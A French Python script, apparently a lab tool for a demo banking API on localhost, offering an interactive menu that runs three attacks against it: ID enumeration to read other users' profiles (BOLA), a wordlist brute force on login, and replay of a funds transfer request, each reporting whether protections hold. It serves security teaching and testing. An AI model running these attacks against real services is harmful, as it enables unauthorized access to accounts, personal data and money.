#!/usr/bin/env python3
"""
MENU INTERACTIF D'ATTAQUES - ESMTbanqueSecure

Permet à n'importe quel utilisateur de tester les 3 principales attaques:
1. BOLA (Broken Object Level Authorization)
2. Brute Force
3. Replay Attack
"""

import requests
import json
import time
import sys
from datetime import datetime

BASE_URL = "http://127.0.0.1:8000"

# Liste des utilisateurs disponibles
USERS = {
    "1": {"username": "ibnou", "password": "hacker123"},
    "2": {"username": "rachidatou", "password": "hacker123"},
    "3": {"username": "marmoha", "password": "hacker123"},
    "4": {"username": "moussa", "password": "hacker123"},
    "5": {"username": "mahamadou", "password": "hacker123"},
}

def print_header(text):
    print(f"\n{'='*70}")
    print(f"  {text}")
    print(f"{'='*70}\n")

def print_menu():
    print("\n" + "="*70)
    print("  ESMTbanqueSecure - MENU D'ATTAQUES INTERACTIF")
    print("="*70)
    print("\nSélectionnez une attaque à tester:\n")
    print("  1. BOLA (Broken Object Level Authorization)")
    print("     → Accès non-autorisé aux données d'autres utilisateurs")
    print("")
    print("  2. BRUTE FORCE")
    print("     → Essayer de multiples mots de passe pour accéder à un compte")
    print("")
    print("  3. REPLAY ATTACK")
    print("     → Rejouer une requête capturée pour dupliquer une action")
    print("")
    print("  4. QUITTER")
    print("")
    print("="*70)

def select_user():
    """Permettre à l'utilisateur de sélectionner son compte"""
    print("\nSélectionnez VOTRE compte (victime/attaquant de base):\n")
    for uid, user_info in USERS.items():
        print(f"  {uid}. {user_info['username']:15} | ID: {uid}")
    
    print("")
    while True:
        choice = input("Votre choix (1-5): ").strip()
        if choice in USERS:
            return choice, USERS[choice]
        print("❌ Choix invalide. Réessayez.")

def login_user(username, password):
    """Connecter un utilisateur et retourner son token"""
    try:
        resp = requests.post(
            f"{BASE_URL}/login",
            json={"username": username, "password": password},
            timeout=5
        )
        if resp.status_code == 200:
            data = resp.json()
            return data.get('token') or data.get('access_token'), data.get('user_id') or data.get('id')
        return None, None
    except:
        return None, None

def test_bola(user_id, token):
    """
    ATTAQUE BOLA: Tenter d'accéder aux données d'autres utilisateurs
    
    Un attaquant avec un compte peut voir les données des autres
    juste en changeant l'ID dans l'URL.
    """
    print_header("ATTAQUE 1: BOLA (Broken Object Level Authorization)")
    
    print(f"Vous êtes connecté en tant que user {user_id}")
    print("\nL'attaque BOLA consiste à accéder aux données d'autres utilisateurs")
    print("juste en changeant l'ID dans l'URL/requête.\n")
    
    print("Test: Essayer d'accéder au profil de TOUS les utilisateurs...\n")
    
    vulnerable_count = 0
    
    for target_id in range(1, 6):
        resp = requests.get(f"{BASE_URL}/v1/profile/{target_id}")
        
        if resp.status_code == 200:
            data = resp.json()
            is_own_account = (str(target_id) == str(user_id))
            marker = "✅ (VOTRE COMPTE)" if is_own_account else "🚨 ACCESSIBLE!"
            
            print(f"User {target_id}: {marker}")
            print(f"  - Username: {data.get('username')}")
            print(f"  - Balance: {data.get('balance')}")
            print(f"  - Email: {data.get('email')}")
            
            if not is_own_account:
                vulnerable_count += 1
            print()
        else:
            print(f"User {target_id}: ❌ Accès refusé (403/404)\n")
    
    print(f"\n{'='*70}")
    if vulnerable_count > 0:
        print(f"🚨 VULNÉRABILITÉ CONFIRMÉE!")
        print(f"   Vous avez accès à {vulnerable_count} autres comptes!")
        print(f"   Vous pouvez voir leurs soldes, emails, données personnelles")
    else:
        print(f"✅ PROTECTION FONCTIONNELLE")
        print(f"   Accès refusé aux autres comptes")
    print(f"{'='*70}\n")

def test_bruteforce():
    """
    ATTAQUE BRUTE FORCE: Tenter de multiples mots de passe
    
    Essayer de se connecter avec différents mots de passe
    pour deviner les credentials d'un utilisateur.
    """
    print_header("ATTAQUE 2: BRUTE FORCE (Essai de multiples mots de passe)")
    
    print("Sélectionnez un compte à attaquer:\n")
    for uid, user_info in USERS.items():
        print(f"  {uid}. {user_info['username']}")
    
    print("")
    target_id = input("ID du compte cible (1-5): ").strip()
    if target_id not in USERS:
        print("❌ Choix invalide")
        return
    
    target_user = USERS[target_id]
    
    # Liste de mots de passe à essayer
    wordlist = [
        "123456", "password", "admin", "qwerty", "letmein",
        "welcome", "monkey", "dragon", "master", "sunshine",
        "hacker123", "test123", "pass123", "admin123", "user123"
    ]
    
    print(f"\n🎯 Cible: {target_user['username']}")
    print(f"📋 Test de {len(wordlist)} mots de passe...\n")
    
    attempts = 0
    success = False
    
    for password in wordlist:
        attempts += 1
        token, uid = login_user(target_user['username'], password)
        
        if token:
            print(f"✅ {attempts}. '{password}' - SUCCÈS!")
            print(f"\n{'='*70}")
            print(f"🚨 COMPTE COMPROMIS!")
            print(f"   Username: {target_user['username']}")
            print(f"   Password: {password}")
            print(f"   Token: {token[:50]}...")
            print(f"{'='*70}\n")
            success = True
            break
        else:
            print(f"❌ {attempts}. '{password}' - échoué")
            time.sleep(0.5)  # Petit délai entre les tentatives
    
    if not success:
        print(f"\n{'='*70}")
        print(f"✅ PROTECTION FONCTIONNELLE")
        print(f"   Aucun mot de passe correct trouvé")
        print(f"   Le compte est protégé")
        print(f"{'='*70}\n")

def test_replay(user_id, token):
    """
    ATTAQUE REPLAY: Rejouer une requête capturée
    
    Capturer un transfert et le rejouer plusieurs fois
    pour dupliquer la transaction.
    """
    print_header("ATTAQUE 3: REPLAY ATTACK (Rejeu de requête)")
    
    print("Cette attaque consiste à capturer une requête légitime et la rejouer")
    print("pour dupliquer une action (ex: un transfert d'argent).\n")
    
    # Sélectionner le destinataire
    print("Sélectionnez à qui envoyer l'argent:\n")
    target_list = [(uid, info['username']) for uid, info in USERS.items() if uid != str(user_id)]
    
    for idx, (uid, username) in enumerate(target_list, 1):
        print(f"  {idx}. {username} (user {uid})")
    
    print("")
    choice = input("Choix: ").strip()
    
    try:
        idx = int(choice) - 1
        target_id, target_username = target_list[idx]
    except:
        print("❌ Choix invalide")
        return
    
    amount = 50
    
    # Soldes avant
    resp = requests.get(f"{BASE_URL}/v1/profile/{user_id}")
    balance_before_attacker = resp.json()["balance"] if resp.status_code == 200 else 0
    
    resp = requests.get(f"{BASE_URL}/v1/profile/{target_id}")
    balance_before_target = resp.json()["balance"] if resp.status_code == 200 else 0
    
    print(f"\n💰 Soldes AVANT:")
    print(f"   Vous: {balance_before_attacker} FCFA")
    print(f"   {target_username}: {balance_before_target} FCFA")
    
    # Payload
    payload = {
        "to_user_id": int(target_id),
        "amount": amount,
        "from_user_id": int(user_id)
    }
    
    # 1er transfert
    print(f"\n1️⃣  Premier transfert: {amount} FCFA à {target_username}")
    resp = requests.post(f"{BASE_URL}/v1/transfer", json=payload)
    if resp.status_code != 200:
        print(f"❌ Erreur: {resp.text}")
        return
    print(f"✅ Succès!")
    
    # Soldes après 1er transfert
    resp = requests.get(f"{BASE_URL}/v1/profile/{user_id}")
    balance_after_1 = resp.json()["balance"] if resp.status_code == 200 else 0
    
    resp = requests.get(f"{BASE_URL}/v1/profile/{target_id}")
    balance_target_1 = resp.json()["balance"] if resp.status_code == 200 else 0
    
    print(f"\n   Soldes après 1er transfert:")
    print(f"   Vous: {balance_before_attacker} → {balance_after_1} (diff: {balance_after_1 - balance_before_attacker})")
    print(f"   {target_username}: {balance_before_target} → {balance_target_1} (diff: {balance_target_1 - balance_before_target})")
    
    # Attendre
    print(f"\n2️⃣  Attendre 12 secondes...")
    for i in range(12, 0, -1):
        print(f"   ⏳ {i}s...", end='\r')
        time.sleep(1)
    print("   ✓ Temps écoulé                 ")
    
    # Rejeu
    print(f"\n3️⃣  Rejouer la MÊME requête...")
    resp = requests.post(f"{BASE_URL}/v1/transfer", json=payload)
    if resp.status_code != 200:
        print(f"   ❌ Rejeu échoué (protection): {resp.text}")
        print(f"\n{'='*70}")
        print(f"✅ PROTECTION FONCTIONNELLE")
        print(f"   La requête rejouée a été bloquée")
        print(f"{'='*70}\n")
        return
    
    print(f"✅ Succès!")
    
    # Soldes après rejeu
    resp = requests.get(f"{BASE_URL}/v1/profile/{user_id}")
    balance_after_2 = resp.json()["balance"] if resp.status_code == 200 else 0
    
    resp = requests.get(f"{BASE_URL}/v1/profile/{target_id}")
    balance_target_2 = resp.json()["balance"] if resp.status_code == 200 else 0
    
    print(f"\n4️⃣  Soldes après rejeu:")
    print(f"   Vous: {balance_after_1} → {balance_after_2} (diff: {balance_after_2 - balance_after_1})")
    print(f"   {target_username}: {balance_target_1} → {balance_target_2} (diff: {balance_target_2 - balance_target_1})")
    
    # Résultat
    print(f"\n{'='*70}")
    if balance_target_2 > balance_target_1:
        print(f"🚨 VULNÉRABILITÉ CONFIRMÉE!")
        print(f"   La requête a été acceptée deux fois!")
        print(f"   Total envoyé: {amount * 2} FCFA")
        print(f"   {target_username} a reçu {amount * 2} FCFA (au lieu de {amount})")
    else:
        print(f"✅ PROTECTION FONCTIONNELLE")
        print(f"   Le rejeu a été bloqué")
    print(f"{'='*70}\n")

def main():
    """Menu principal interactif"""
    
    while True:
        print_menu()
        choice = input("Votre choix (1-4): ").strip()
        
        if choice == "4":
            print("\n👋 Au revoir!")
            break
        
        if choice == "1":
            # BOLA
            print("\n📝 Sélectionnez votre compte...")
            user_id, user_info = select_user()
            token, uid = login_user(user_info['username'], user_info['password'])
            
            if token:
                print(f"\n✅ Connecté en tant que {user_info['username']}")
                test_bola(user_id, token)
            else:
                print(f"❌ Échec de connexion")
        
        elif choice == "2":
            # BRUTE FORCE
            test_bruteforce()
        
        elif choice == "3":
            # REPLAY
            print("\n📝 Sélectionnez votre compte...")
            user_id, user_info = select_user()
            token, uid = login_user(user_info['username'], user_info['password'])
            
            if token:
                print(f"\n✅ Connecté en tant que {user_info['username']}")
                test_replay(user_id, token)
            else:
                print(f"❌ Échec de connexion")
        
        else:
            print("❌ Choix invalide. Réessayez.")

if __name__ == "__main__":
    print("\n")
    print("✅ Bienvenue dans ESMTbanqueSecure - Menu d'attaques interactif")
    print("   Tous les utilisateurs peuvent tester les attaques")
    print()
    
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n👋 Interruption détectée. Au revoir!")
        sys.exit(0)
